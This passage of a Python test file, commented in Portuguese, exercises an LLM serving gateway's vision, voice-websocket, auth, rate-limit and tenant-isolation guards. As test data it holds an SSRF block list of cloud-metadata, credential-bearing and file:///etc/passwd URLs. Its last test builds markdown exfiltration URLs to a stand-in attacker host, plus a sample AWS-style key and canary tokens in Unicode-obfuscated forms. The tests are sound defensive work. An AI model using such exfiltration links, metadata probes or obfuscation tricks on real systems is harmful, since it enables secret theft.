            )
        return httpx.Response(404)

    async def _run() -> None:
        png_bytes = _build_minimal_png(width=32, height=24)
        png_b64 = base64.b64encode(png_bytes).decode("ascii")
        expected_sha256 = hashlib.sha256(png_bytes).hexdigest()

        oversized_png = _build_minimal_png(width=32, height=24, extra_chunk_bytes=512)
        oversized_b64 = base64.b64encode(oversized_png).decode("ascii")

        highres_png = _build_minimal_png(width=2048, height=1024)
        highres_b64 = base64.b64encode(highres_png).decode("ascii")

        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                ollama_base_url="http://ollama.local",
                api_bearer_token="token-visao",
                rate_limit_requests=10,
                rate_limit_window_seconds=60.0,
                max_vision_payload_bytes=256,
                max_vision_width=1024,
                max_vision_height=1024,
                max_vision_pixels=1_048_576,
                vision_signing_key=signing_key,
            ),
            upstream_client=mock_client,
        )
        headers = {"Authorization": "Bearer token-visao"}
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            # 1) Reutilização de auth -> 401 sem token.
            unauth = await client.post(
                "/v1/serving/vision/extract",
                json={
                    "tenant_id": "tenant-vis",
                    "model": "qwen2.5-vl-7b",
                    "backend": ServingBackend.VLLM.value,
                    "mime_type": "image/png",
                    "image_base64": png_b64,
                },
            )
            assert unauth.status_code == 401

            # 2) Payload acima do teto de bytes -> 413 fail-closed sem chamar upstream.
            too_large = await client.post(
                "/v1/serving/vision/extract",
                headers=headers,
                json={
                    "tenant_id": "tenant-vis",
                    "model": "qwen2.5-vl-7b",
                    "backend": ServingBackend.VLLM.value,
                    "mime_type": "image/png",
                    "image_base64": oversized_b64,
                },
            )
            assert too_large.status_code == 413
            assert too_large.json()["error"] == "payload_too_large"
            assert too_large.json()["fail_closed"] is True
            assert len(upstream_calls) == 0

            # 3) Resolução acima do limite -> 422 fail-closed.
            too_high_res = await client.post(
                "/v1/serving/vision/extract",
                headers=headers,
                json={
                    "tenant_id": "tenant-vis",
                    "model": "qwen2.5-vl-7b",
                    "backend": ServingBackend.VLLM.value,
                    "mime_type": "image/png",
                    "image_base64": highres_b64,
                },
            )
            assert too_high_res.status_code == 422
            assert too_high_res.json()["error"] == "resolution_exceeded"
            assert too_high_res.json()["fail_closed"] is True

            # 4) MIME não permitido -> 422; cabeçalho forjado -> 422.
            bad_mime = await client.post(
                "/v1/serving/vision/extract",
                headers=headers,
                json={
                    "tenant_id": "tenant-vis",
                    "model": "qwen2.5-vl-7b",
                    "mime_type": "image/svg+xml",
                    "image_base64": png_b64,
                },
            )
            assert bad_mime.status_code == 422

            forged_header = await client.post(
                "/v1/serving/vision/extract",
                headers=headers,
                json={
                    "tenant_id": "tenant-vis",
                    "model": "qwen2.5-vl-7b",
                    "mime_type": "image/png",
                    "image_base64": base64.b64encode(b"not-a-png-header-at-all").decode("ascii"),
                },
            )
            assert forged_header.status_code == 422
            assert forged_header.json()["error"] == "invalid_image_header"

            # 5) Caminho feliz vLLM: retorna GroundedDocumentResult assinado e ancorado ao image_sha256.
            vllm_resp = await client.post(
                "/v1/serving/vision/extract",
                headers=headers,
                json={
                    "tenant_id": "tenant-vis",
                    "model": "qwen2.5-vl-7b",
                    "backend": ServingBackend.VLLM.value,
                    "mime_type": "image/png",
                    "image_base64": png_b64,
                    "expected_image_sha256": expected_sha256,
                },
            )
            assert vllm_resp.status_code == 200
            vllm_body = vllm_resp.json()
            assert vllm_body["fail_closed"] is True
            result = vllm_body["result"]
            assert result["image_sha256"] == expected_sha256
            assert result["width"] == 32
            assert result["height"] == 24
            assert result["payload_bytes"] == len(png_bytes)
            assert len(result["regions"]) == 2
            assert all(r["image_sha256"] == expected_sha256 for r in result["regions"])
            assert result["signature_alg"] == "hmac-sha256"
            expected_sig = hmac.new(
                signing_key,
                b"AKG:VISION:SIGN:v1\0"
                + expected_sha256.encode("ascii")
                + result["record_digest"].encode("ascii"),
                hashlib.sha256,
            ).hexdigest()
            assert hmac.compare_digest(result["signature"], expected_sig)

            # 6) Caminho feliz Ollama vision.
            ollama_resp = await client.post(
                "/v1/serving/vision/extract",
                headers=headers,
                json={
                    "tenant_id": "tenant-vis",
                    "model": "llava:7b",
                    "backend": ServingBackend.OLLAMA.value,
                    "mime_type": "image/png",
                    "image_base64": png_b64,
                },
            )
            assert ollama_resp.status_code == 200
            ollama_res = ollama_resp.json()["result"]
            assert ollama_res["image_sha256"] == expected_sha256
            assert ollama_res["regions"][0]["image_sha256"] == expected_sha256
            assert ollama_res["regions"][0]["text"] == "Recibo Ollama Vision"

        await mock_client.aclose()

        # 7) Fail-closed 503 quando backend VLM/OCR está indisponível + rate limit 429.
        def failing_handler(request: httpx.Request) -> httpx.Response:
            raise httpx.ConnectError("vlm offline", request=request)

        failing_client = httpx.AsyncClient(transport=httpx.MockTransport(failing_handler))
        offline_app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                allow_insecure_unauthenticated=True,
                rate_limit_requests=1,
                rate_limit_window_seconds=60.0,
            ),
            upstream_client=failing_client,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=offline_app), base_url="http://gateway.test"
        ) as client:
            down = await client.post(
                "/v1/serving/vision/extract",
                json={
                    "tenant_id": "tenant-down",
                    "model": "qwen2.5-vl-7b",
                    "mime_type": "image/png",
                    "image_base64": png_b64,
                },
            )
            assert down.status_code == 503
            assert down.json()["fail_closed"] is True

            limited = await client.post(
                "/v1/serving/vision/extract",
                json={
                    "tenant_id": "tenant-down",
                    "model": "qwen2.5-vl-7b",
                    "mime_type": "image/png",
                    "image_base64": png_b64,
                },
            )
            assert limited.status_code == 429

        await failing_client.aclose()

    asyncio.run(_run())
    assert any("/v1/chat/completions" in url for url, _ in upstream_calls)
    assert any("/api/chat" in url for url, _ in upstream_calls)


def test_voice_websocket_stt_llm_tts_and_barge_in_cancellation() -> None:
    """Valida pipeline incremental STT -> LLM -> TTS, barge-in determinístico, audio_sha256 e 503 fail-closed."""
    llm_cancelled_turns: list[str] = []
    tts_cancelled_count = 0

    class _SlowVllmVoiceStream(httpx.AsyncByteStream):
        def __init__(self, tokens: list[str], *, delay_between: float, turn_tag: str) -> None:
            self._tokens = tokens
            self._delay_between = delay_between
            self._turn_tag = turn_tag

        async def __aiter__(self) -> AsyncIterator[bytes]:
            try:
                for idx, tok in enumerate(self._tokens):
                    if idx > 0 and self._delay_between > 0:
                        await asyncio.sleep(self._delay_between)
                    chunk = json.dumps({"choices": [{"delta": {"content": tok}}]})
                    yield f"data: {chunk}\n\n".encode()
                yield b"data: [DONE]\n\n"
            except asyncio.CancelledError:
                llm_cancelled_turns.append(self._turn_tag)
                raise

    class _ControllableTtsAdapter:
        def __init__(self, *, delay_after_first: float = 0.0) -> None:
            self._delay_after_first = delay_after_first

        async def stream_synthesize(
            self,
            text_deltas: AsyncIterator[str],
            *,
            voice: str,
            language: str,
        ) -> AsyncIterator[TtsAudioChunk]:
            nonlocal tts_cancelled_count
            del voice, language
            idx = 0
            try:
                async for delta in text_deltas:
                    if idx > 0 and self._delay_after_first > 0:
                        await asyncio.sleep(self._delay_after_first)
                    yield TtsAudioChunk(
                        audio_bytes=f"pcm:{delta}".encode(),
                        mime_type="audio/pcm;rate=16000",
                        chunk_index=idx,
                        is_final=False,
                    )
                    idx += 1
            except asyncio.CancelledError:
                tts_cancelled_count += 1
                raise

    class _DeterministicSttAdapter:
        async def stream_transcribe(
            self,
            audio_chunks: AsyncIterator[bytes],
            *,
            mime_type: str,
            language: str,
            sample_rate_hz: int,
        ) -> AsyncIterator[TranscriptChunk]:
            del mime_type, language, sample_rate_hz
            parts: list[str] = []
            async for raw in audio_chunks:
                decoded = raw.decode("utf-8", errors="ignore")
                parts.append(decoded)
                yield TranscriptChunk(text=decoded, is_final=False)
            if parts:
                yield TranscriptChunk(text="", is_final=True)

    def vllm_handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        user_text = body["messages"][-1]["content"]
        if "interromper" in user_text:
            return httpx.Response(
                200,
                stream=_SlowVllmVoiceStream(
                    ["Primeiro trecho ", "trecho tardio bloqueado ", "nunca deve vazar."],
                    delay_between=2.0,
                    turn_tag=user_text,
                ),
                headers={"content-type": "text/event-stream"},
            )
        return httpx.Response(
            200,
            stream=_SlowVllmVoiceStream(
                ["Resposta ", "confirmada."],
                delay_between=0.0,
                turn_tag=user_text,
            ),
            headers={"content-type": "text/event-stream"},
        )

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(vllm_handler))
    app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            api_bearer_token="segredo-voz",
            max_barge_in_cancel_ms=150.0,
            max_audio_frame_bytes=1024,
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
        stt_adapter=_DeterministicSttAdapter(),
        tts_adapter=_ControllableTtsAdapter(delay_after_first=0.0),
    )

    voice_headers = {"Authorization": "Bearer segredo-voz"}
    with TestClient(app) as client:
        # 1) Turno completo: STT incremental -> LLM incremental -> TTS chunked -> turn_completed + audio_sha256.
        with client.websocket_connect("/v1/serving/voice/ws", headers=voice_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-voz",
                    "model": "qwen2.5-7b-instruct",
                    "backend": "vllm",
                    "mime_type": "audio/wav",
                    "sample_rate_hz": 16000,
                    "language": "pt-BR",
                    "latency_budget": {
                        "max_barge_in_cancel_ms": 150.0,
                        "max_audio_frame_bytes": 1024,
                    },
                }
            )
            part1 = b"status "
            part2 = b"operacional"
            expected_sha256 = hashlib.sha256(part1 + part2).hexdigest()

            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-ok-1",
                    "audio_b64": base64.b64encode(part1).decode("ascii"),
                    "vad_speech": True,
                    "end_of_turn": False,
                }
            )
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-ok-1",
                    "audio_b64": base64.b64encode(part2).decode("ascii"),
                    "vad_speech": True,
                    "end_of_turn": True,
                }
            )

            collected: list[dict[str, Any]] = []
            while True:
                evt = ws.receive_json()
                collected.append(evt)
                if evt["event"] == VoiceEventType.TURN_COMPLETED.value:
                    break

            transcript_deltas = [
                e["delta"]
                for e in collected
                if e["event"] == VoiceEventType.TRANSCRIPT_DELTA.value and e.get("delta")
            ]
            llm_deltas = [
                e["delta"] for e in collected if e["event"] == VoiceEventType.LLM_DELTA.value
            ]
            tts_chunks = [
                base64.b64decode(e["audio_b64"])
                for e in collected
                if e["event"] == VoiceEventType.TTS_AUDIO_CHUNK.value
            ]
            assert transcript_deltas == ["status ", "operacional"]
            assert llm_deltas == ["Resposta ", "confirmada."]
            assert tts_chunks == [b"pcm:Resposta ", b"pcm:confirmada."]
            completed = collected[-1]
            assert completed["turn_id"] == "turn-ok-1"
            assert completed["transcript"] == "status operacional"
            assert completed["answer"] == "Resposta confirmada."
            assert completed["audio_sha256"] == expected_sha256
            assert completed["mime_type"] == "audio/wav"

            # 2) Barge-in explícito durante síntese ativa cancela llm_task e tts_task sem vazar áudio tardio.
            barge_audio = b"interromper agora"
            expected_barge_sha256 = hashlib.sha256(barge_audio).hexdigest()
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-barge-2",
                    "audio_b64": base64.b64encode(barge_audio).decode("ascii"),
                    "vad_speech": True,
                    "end_of_turn": True,
                }
            )

            # Aguarda o primeiro chunk de TTS em voo antes de disparar barge_in.
            saw_first_tts = False
            while not saw_first_tts:
                evt = ws.receive_json()
                assert evt["turn_id"] == "turn-barge-2"
                if evt["event"] == VoiceEventType.TTS_AUDIO_CHUNK.value:
                    assert base64.b64decode(evt["audio_b64"]) == b"pcm:Primeiro trecho "
                    saw_first_tts = True

            ws.send_json(
                {
                    "event": "barge_in",
                    "turn_id": "turn-barge-2",
                    "reason": "usuario_falou",
                }
            )

            interrupted_event: dict[str, Any] | None = None
            leaked_after_interrupt: list[dict[str, Any]] = []
            while interrupted_event is None:
                evt = ws.receive_json()
                if evt["event"] == VoiceEventType.TURN_INTERRUPTED.value:
                    interrupted_event = evt
                elif evt.get("turn_id") == "turn-barge-2":
                    # Nenhum chunk tardio pode chegar depois do primeiro trecho.
                    leaked_after_interrupt.append(evt)

            assert interrupted_event["turn_id"] == "turn-barge-2"
            assert interrupted_event["audio_sha256"] == expected_barge_sha256
            assert interrupted_event["reason"] == "usuario_falou"
            assert interrupted_event["cancel_latency_ms"] < 150.0
            assert leaked_after_interrupt == []
            assert any("interromper agora" in t for t in llm_cancelled_turns)
            assert tts_cancelled_count >= 1

            # 3) Barge-in implícito via novo frame audio_chunk com vad_speech=True durante síntese ativa.
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-vad-3",
                    "audio_b64": base64.b64encode(b"interromper via vad").decode("ascii"),
                    "vad_speech": True,
                    "end_of_turn": True,
                }
            )
            while True:
                evt = ws.receive_json()
                if evt["event"] == VoiceEventType.TTS_AUDIO_CHUNK.value:
                    break

            follow_audio = b"novo turno limpo"
            expected_follow_sha256 = hashlib.sha256(follow_audio).hexdigest()
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-fresh-4",
                    "audio_b64": base64.b64encode(follow_audio).decode("ascii"),
                    "vad_speech": True,
                    "end_of_turn": True,
                }
            )

            post_vad_events: list[dict[str, Any]] = []
            while True:
                evt = ws.receive_json()
                post_vad_events.append(evt)
                if (
                    evt["event"] == VoiceEventType.TURN_COMPLETED.value
                    and evt.get("turn_id") == "turn-fresh-4"
                ):
                    break

            interrupt_idx = next(
                i
                for i, e in enumerate(post_vad_events)
                if e["event"] == VoiceEventType.TURN_INTERRUPTED.value
                and e["turn_id"] == "turn-vad-3"
            )
            assert post_vad_events[interrupt_idx]["reason"] == "vad_barge_in"
            assert post_vad_events[interrupt_idx]["cancel_latency_ms"] < 150.0
            # Zero áudio tardio de turn-vad-3 após turn_interrupted.
            late_from_old = [
                e for e in post_vad_events[interrupt_idx + 1 :] if e.get("turn_id") == "turn-vad-3"
            ]
            assert late_from_old == []
            assert post_vad_events[-1]["audio_sha256"] == expected_follow_sha256
            assert post_vad_events[-1]["answer"] == "Resposta confirmada."

        # 4) Orçamento de tamanho de frame (max_audio_frame_bytes=1024) falha fechado com 413.
        with client.websocket_connect("/v1/serving/voice/ws", headers=voice_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-voz",
                    "model": "qwen2.5-7b-instruct",
                    "backend": "vllm",
                }
            )
            oversized = b"\x00" * 2048
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-oversized",
                    "audio_b64": base64.b64encode(oversized).decode("ascii"),
                    "end_of_turn": True,
                }
            )
            err = ws.receive_json()
            assert err["event"] == VoiceEventType.ERROR.value
            assert err["error_code"] == "audio_frame_too_large"
            assert err["http_status"] == 413
            assert err["fail_closed"] is True

    # 5) Fail-closed 503 quando adaptadores Whisper/Piper ou LLM upstream estão indisponíveis.
    unconfigured_app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            allow_insecure_unauthenticated=True,
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
        stt_adapter=WhisperStreamingSttAdapter(base_url=None),
        tts_adapter=PiperStreamingTtsAdapter(base_url=None),
    )
    with (
        TestClient(unconfigured_app) as client,
        client.websocket_connect("/v1/serving/voice/ws") as ws,
    ):
        ws.send_json(
            {
                "tenant_id": "tenant-503",
                "model": "qwen2.5-7b-instruct",
                "backend": "vllm",
            }
        )
        ws.send_json(
            {
                "event": "audio_chunk",
                "turn_id": "turn-503",
                "audio_b64": base64.b64encode(b"teste 503").decode("ascii"),
                "end_of_turn": True,
            }
        )
        err = ws.receive_json()
        assert err["event"] == VoiceEventType.ERROR.value
        assert err["error_code"] == "stt_unavailable"
        assert err["http_status"] == 503
        assert err["fail_closed"] is True

    asyncio.run(mock_client.aclose())


def test_voice_websocket_adapters_http_and_upstream_503_fail_closed() -> None:
    """Valida adaptadores HTTP Whisper/Piper no pipeline de voz e falha 503 em LLM/TTS indisponíveis."""
    tts_should_fail = False
    llm_should_fail = False

    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/v1/audio/transcriptions":
            return httpx.Response(200, json={"text": request.content.decode("utf-8")})
        if request.url.path == "/v1/chat/completions":
            if llm_should_fail:
                raise httpx.ConnectError("vllm offline", request=request)
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(["Olá ", "Arkhe."]),
                headers={"content-type": "text/event-stream"},
            )
        if request.url.path == "/v1/audio/speech":
            if tts_should_fail:
                return httpx.Response(503, text="piper indisponivel")
            body = json.loads(request.content.decode("utf-8"))
            return httpx.Response(200, content=f"wav:{body['input']}".encode())
        return httpx.Response(404)

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            whisper_base_url="http://whisper.local",
            piper_base_url="http://piper.local",
            allow_insecure_unauthenticated=True,
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
    )

    with TestClient(app) as client:
        # 1) Caminho feliz com adaptadores HTTP Whisper + vLLM + Piper.
        with client.websocket_connect("/v1/serving/voice/ws") as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-http-voz",
                    "model": "qwen2.5-7b-instruct",
                    "backend": "vllm",
                }
            )
            raw_audio = b"saudacao"
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-http-1",
                    "audio_b64": base64.b64encode(raw_audio).decode("ascii"),
                    "end_of_turn": True,
                }
            )
            events: list[dict[str, Any]] = []
            while True:
                evt = ws.receive_json()
                events.append(evt)
                if evt["event"] == VoiceEventType.TURN_COMPLETED.value:
                    break
            audio_out = [
                base64.b64decode(e["audio_b64"])
                for e in events
                if e["event"] == VoiceEventType.TTS_AUDIO_CHUNK.value
            ]
            assert audio_out == ["wav:Olá ".encode(), b"wav:Arkhe."]
            assert events[-1]["audio_sha256"] == hashlib.sha256(raw_audio).hexdigest()

        # 2) Falha 503 fail-closed quando LLM upstream está indisponível.
        llm_should_fail = True
        with client.websocket_connect("/v1/serving/voice/ws") as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-http-voz",
                    "model": "qwen2.5-7b-instruct",
                    "backend": "vllm",
                }
            )
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-llm-503",
                    "audio_b64": base64.b64encode(b"teste llm 503").decode("ascii"),
                    "end_of_turn": True,
                }
            )
            err_llm: dict[str, Any] | None = None
            while err_llm is None:
                evt = ws.receive_json()
                if evt["event"] == VoiceEventType.ERROR.value:
                    err_llm = evt
            assert err_llm["http_status"] == 503
            assert err_llm["error_code"] == "vllm_unavailable"
            assert err_llm["fail_closed"] is True
        llm_should_fail = False

        # 3) Falha 503 fail-closed quando TTS Piper retorna 503.
        tts_should_fail = True
        with client.websocket_connect("/v1/serving/voice/ws") as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-http-voz",
                    "model": "qwen2.5-7b-instruct",
                    "backend": "vllm",
                }
            )
            ws.send_json(
                {
                    "event": "audio_chunk",
                    "turn_id": "turn-tts-503",
                    "audio_b64": base64.b64encode(b"teste tts 503").decode("ascii"),
                    "end_of_turn": True,
                }
            )
            err_tts: dict[str, Any] | None = None
            while err_tts is None:
                evt = ws.receive_json()
                if evt["event"] == VoiceEventType.ERROR.value:
                    err_tts = evt
            assert err_tts["http_status"] == 503
            assert err_tts["error_code"] == "tts_upstream_error"
            assert err_tts["fail_closed"] is True

    asyncio.run(mock_client.aclose())


def test_serving_gateway_fail_closed_auth_ws_and_job_tenant_isolation() -> None:
    """Garante fail-closed em auth, remoção de ?token= no WS, rate-limit, max_stream_bytes, anti-IDOR por tenant, URLs upstream e sanitização de erros."""
    # 1) Fail-closed por padrão sem api_bearer_token e sem allow_insecure_unauthenticated=True.
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        GatewayConfig()
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        GatewayConfig(api_bearer_token="   ")
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        create_serving_gateway_app()

    # 2) Validação de URLs upstream rejeita metadados/link-local/IMDS IPv6, redes privadas/CGNAT/ULA, credenciais embutidas e esquemas não-HTTP(S).
    bad_urls = [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.10.20:8000",
        "http://[fe80::1]:8000",
        "http://[::ffff:169.254.169.254]:8000",
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://[::ffff:10.0.0.1]:8000",
        "http://100.64.0.1:8000",
        "http://10.0.0.1:8000",
        "http://[fd12:3456:789a::1]:8000",
        "http://metadata.google.internal",
        "http://0.0.0.0:8000",
        "http://user:pass@vllm.local:8000",
        "https://token@ollama.local",
        "ftp://vllm.local:8000",
        "file:///etc/passwd",
    ]
    for bad_url in bad_urls:
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            GatewayConfig(vllm_base_url=bad_url, api_bearer_token="tok-ok")
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            GatewayConfig(ollama_base_url=bad_url, api_bearer_token="tok-ok")
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            GatewayConfig(arkhe_ask_url=bad_url, api_bearer_token="tok-ok")

    # Opt-in explícito allow_private_upstreams=True libera RFC1918/CGNAT/ULA internos,
    # mas NUNCA libera IMDS IPv4 (169.254.169.254) nem AWS IPv6 IMDS (fd00:ec2::254).
    private_cfg = GatewayConfig(
        vllm_base_url="http://10.0.0.5:8000",
        ollama_base_url="http://100.64.0.1:11434",
        arkhe_ask_url="http://[fd12:3456:789a::1]:8080",
        api_bearer_token="tok-ok",
        allow_private_upstreams=True,
    )
    assert private_cfg.allow_private_upstreams is True
    for always_blocked_imds in (
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/",
        "http://[fe80::1]:8000",
    ):
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            GatewayConfig(
                vllm_base_url=always_blocked_imds,
                api_bearer_token="tok-ok",
                allow_private_upstreams=True,
            )

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        prompt = body["messages"][0]["content"]
        if "grande" in prompt:
            return httpx.Response(200, content=_vllm_sse_bytes(["A" * 16, "B" * 16]))
        if "worker-boom" in prompt:
            raise RuntimeError("secret-worker-stack-trace-leak")
        return httpx.Response(200, content=_vllm_sse_bytes(["Usa BLAKE3."]))

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    queue = InMemoryJobQueue()
    app = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
            api_bearer_token="segredo-forte",
            rate_limit_requests=2,
            rate_limit_window_seconds=60.0,
            max_stream_bytes=20,
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
        job_queue=queue,
        run_background_worker=True,
    )

    auth_headers = {"Authorization": "Bearer segredo-forte"}

    with TestClient(app) as client:
        # 3) WebSocket /v1/serving/ws e /v1/serving/voice/ws rejeitam credencial via query-string ?token=...
        with pytest.raises(WebSocketDisconnect) as exc_ws_query:
            with client.websocket_connect("/v1/serving/ws?token=segredo-forte"):
                pass
        assert exc_ws_query.value.code == 1008

        with pytest.raises(WebSocketDisconnect) as exc_voice_query:
            with client.websocket_connect("/v1/serving/voice/ws?token=segredo-forte"):
                pass
        assert exc_voice_query.value.code == 1008

        # 4) WebSocket com Authorization header respeita max_stream_bytes (413) e rate-limit (429).
        with client.websocket_connect("/v1/serving/ws", headers=auth_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-ws-limit",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Resposta grande excede teto",
                    "evidence": [{"id": "ev-1", "text": "BLAKE3"}],
                }
            )
            first = ws.receive_json()
            assert first["event"] == StreamEventType.TOKEN.value
            second = ws.receive_json()
            assert second["event"] == StreamEventType.ERROR.value
            assert second["error_code"] == "stream_size_limit_exceeded"
            assert second["http_status"] == 413
            assert second["fail_closed"] is True

        # Segunda chamada no mesmo tenant consome a 2ª cota (válida).
        with client.websocket_connect("/v1/serving/ws", headers=auth_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-ws-limit",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Qual hash?",
                    "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                }
            )
            frames = [ws.receive_json() for _ in range(3)]
            assert frames[-1]["event"] == StreamEventType.DONE.value

        # Terceira chamada no mesmo tenant excede rate_limit_requests=2 -> 429 fail-closed.
        with client.websocket_connect("/v1/serving/ws", headers=auth_headers) as ws:
            ws.send_json(
                {
                    "tenant_id": "tenant-ws-limit",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Terceira chamada bloqueada",
                    "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                }
            )
            limited_evt = ws.receive_json()
            assert limited_evt["event"] == StreamEventType.ERROR.value
            assert limited_evt["error_code"] == "rate_limit_exceeded"
            assert limited_evt["http_status"] == 429
            assert limited_evt["fail_closed"] is True

        # 5) Erro de validação no WS não vaza str(exc) bruto do Pydantic.
        with client.websocket_connect("/v1/serving/ws", headers=auth_headers) as ws:
            ws.send_json({"tenant_id": "tenant-err", "model": "qwen2.5", "extra_field_xyz": 1})
            err_evt = ws.receive_json()
            assert err_evt["event"] == StreamEventType.ERROR.value
            assert err_evt["error_code"] == "invalid_request"
            assert err_evt["http_status"] == 422
            assert "extra_field_xyz" not in err_evt["detail"]
            assert "validation error" not in err_evt["detail"].lower()

        # 6) Isolamento multi-tenant (anti-IDOR) e rate-limit em GET /v1/serving/jobs/{job_id}.
        enqueue_resp = client.post(
            "/v1/serving/jobs",
            headers=auth_headers,
            json={
                "request": {
                    "tenant_id": "tenant-a",
                    "model": "qwen2.5",
                    "prompt": "Consulta isolada",
                    "evidence": [{"id": "ev-a", "text": "Usa BLAKE3."}],
                }
            },
        )
        assert enqueue_resp.status_code == 202
        job_id = enqueue_resp.json()["job_id"]

        # Sem X-Tenant-Id -> 403
        missing_tenant = client.get(f"/v1/serving/jobs/{job_id}", headers=auth_headers)
        assert missing_tenant.status_code in {403, 404}

        # Com X-Tenant-Id divergente (tenant-b) -> 404 (bloqueia IDOR)
        wrong_tenant = client.get(
            f"/v1/serving/jobs/{job_id}",
            headers={**auth_headers, "X-Tenant-Id": "tenant-b"},
        )
        assert wrong_tenant.status_code in {403, 404}

        # Com X-Tenant-Id correto (tenant-a) -> 200
        ok_tenant = client.get(
            f"/v1/serving/jobs/{job_id}",
            headers={**auth_headers, "X-Tenant-Id": "tenant-a"},
        )
        assert ok_tenant.status_code == 200
        assert ok_tenant.json()["tenant_id"] == "tenant-a"

        # Rate-limit também aplicado em GET /v1/serving/jobs/{job_id} (tenant-a já usou 2 cotas: POST + GET).
        rate_limited_job = client.get(
            f"/v1/serving/jobs/{job_id}",
            headers={**auth_headers, "X-Tenant-Id": "tenant-a"},
        )
        assert rate_limited_job.status_code == 429

        # 7) Erro inesperado no worker assíncrono não vaza str(exc) bruto.
        boom_resp = client.post(
            "/v1/serving/jobs",
            headers=auth_headers,
            json={
                "request": {
                    "tenant_id": "tenant-boom",
                    "model": "qwen2.5",
                    "prompt": "worker-boom",
                    "evidence": [{"id": "ev-b", "text": "Usa BLAKE3."}],
                }
            },
        )
        assert boom_resp.status_code == 202
        boom_job_id = boom_resp.json()["job_id"]
        boom_poll = client.get(
            f"/v1/serving/jobs/{boom_job_id}",
            headers={**auth_headers, "X-Tenant-Id": "tenant-boom"},
        )
        assert boom_poll.status_code == 200
        assert "secret-worker-stack-trace-leak" not in (boom_poll.json().get("detail") or "")

    asyncio.run(mock_client.aclose())


def test_sse_egress_blocks_canary_secret_and_markdown_exfil_url() -> None:
    """Valida bloqueio fail-closed em `_live_sse` e `_buffered_sse` para segredos, canários, Markdown exfiltrante e `R0`."""
    secret_value = "AKIAIOSFODNN7EXAMPLE"
    canary_value = "ARKHE_CANARY_SSE_9911"
    custom_canary = "HONEYPOT_SSE_TOKEN_42"
    exfil_img_url = "https://evil.exfil.example/pixel.png?leak=topsecret"
    exfil_link_url = "https://evil.exfil.example/collect?data=credential"
    allowed_img_url = "https://cdn.arkhe.gov.br/logo.png"
    obfuscated_secret_zwsp = "AK\u200bIA\u2800IOSF\u3164ODNN7EXAMPLE"
    obfuscated_secret_fullwidth = (
        "\uff21\uff2b\uff29\uff21\uff29\uff2f\uff33\uff26\uff2f\uff24"
        "\uff2e\uff2e\uff17\uff25\uff38\uff21\uff2d\uff30\uff2c\uff25"
    )
    obfuscated_secret_cyrillic = "\u0410\u041a\u0406\u0410IOSFODNN7EXAMPLE"
    obfuscated_secret = "\u0410KI\u200bAIOSFODNN7EXAMPLE"
    obfuscated_canary_cyrillic = (
        "\u0410R\u041a\u041d\u0415\u200b_\u0421\u0410N\u0410RY\u2800_SSE\u3164_9911"
    )
    obfuscated_canary = "\u0410RKHE\u2800_CANARY\u3164_SSE_9911"
    obfuscated_custom_canary_cyrillic = "H\u041eNEY\u0420\u041eT\u200b_SSE\u3164_TOKEN_42"
    obfuscated_custom_canary = (
        "\uff28\uff2f\uff2e\uff25\uff39\uff30\uff2f\uff34\uff3fSSE\u2060_TOKEN\u00ad_42"
    )
    obfuscated_exfil_img_url = "https\u200b://evil\u2800.exfil.example/pixel.png?leak=topsecret"
